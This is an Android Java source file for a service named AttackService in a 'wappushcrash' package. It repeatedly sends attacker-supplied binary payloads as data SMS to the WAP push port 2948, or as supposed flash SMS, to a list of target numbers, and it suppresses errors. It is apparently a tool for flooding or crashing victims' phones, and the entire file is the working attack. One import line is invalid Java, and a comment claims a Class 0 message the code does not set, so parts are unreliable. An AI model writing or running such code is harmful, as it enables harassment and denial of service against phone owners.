package com.markb.wappushcrash;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.app.PendingIntent as AndroidPendingIntent;

import java.util.ArrayList;
import java.util.List;

public class AttackService extends Service {
    private Handler handler = new Handler(Looper.getMainLooper());
    private Runnable runnable;
    private boolean isRunning = false;
    private int targetCount = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && intent.getAction() != null) {
            if (intent.getAction().equals("START_ATTACK")) {
                startAttack(intent);
            } else if (intent.getAction().equals("STOP_ATTACK")) {
                stopAttack();
            }
        }
        return START_STICKY;
    }

    private void startAttack(Intent intent) {
        if (isRunning) return;
        isRunning = true;
        targetCount = 0;

        String[] targets = intent.getStringArrayExtra("targets");
        long delay = intent.getLongExtra("delay", 1200);
        int maxPackets = intent.getIntExtra("maxPackets", 0);
        int subId = intent.getIntExtra("subId", -1);
        byte[] pdu = intent.getByteArrayExtra("pdu");
        boolean flashSms = intent.getBooleanExtra("flashSms", false);

        Notification notification = new Notification.Builder(this, "ATTACK_CHANNEL")
                .setContentTitle("Attack Service Running")
                .setContentText("Dispatching packets...")
                .setSmallIcon(android.R.drawable.ic_dialog_alert)
                .build();
        startForeground(1, notification);

        runnable = new Runnable() {
            @Override
            public void run() {
                if (!isRunning) return;
                if (maxPackets > 0 && targetCount >= maxPackets) {
                    stopAttack();
                    return;
                }
                if (targets != null && targets.length > 0) {
                    String dest = targets[targetCount % targets.length];
                    sendPayload(dest, subId, pdu, flashSms);
                    targetCount++;
                    updateNotification(targetCount);
                    handler.postDelayed(this, delay);
                } else {
                    stopAttack();
                }
            }
        };
        handler.post(runnable);
    }

    private void sendPayload(String dest, int subId, byte[] pdu, boolean flashSms) {
        try {
            SmsManager mgr = getSystemService(SmsManager.class);
            if (subId != -1) mgr = mgr.createForSubscriptionId(subId);

            if (flashSms) {
                // Class 0 (Flash SMS) - Text based
                mgr.sendTextMessage(dest, null, new String(pdu), null, null);
            } else {
                // Data SMS to specific port
                mgr.sendDataMessage(dest, null, (short) 2948, pdu, null, null);
            }
        } catch (Exception e) {
            // silent fail in background
        }
    }

    private void updateNotification(int count) {
        NotificationManager nm = getSystemService(NotificationManager.class);
        Notification notification = new Notification.Builder(this, "ATTACK_CHANNEL")
                .setContentTitle("Attack Service Running")
                .setContentText("Packets Dispatched: " + count)
                .setSmallIcon(android.R.drawable.ic_dialog_alert)
                .setOnlyAlertOnce(true)
                .build();
        nm.notify(1, notification);
    }

    private void stopAttack() {
        isRunning = false;
        if (runnable != null) handler.removeCallbacks(runnable);
        stopForeground(true);
        stopSelf();
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        isRunning = false;
        if (runnable != null) handler.removeCallbacks(runnable);
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    "ATTACK_CHANNEL",
                    "Attack Service",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }
}
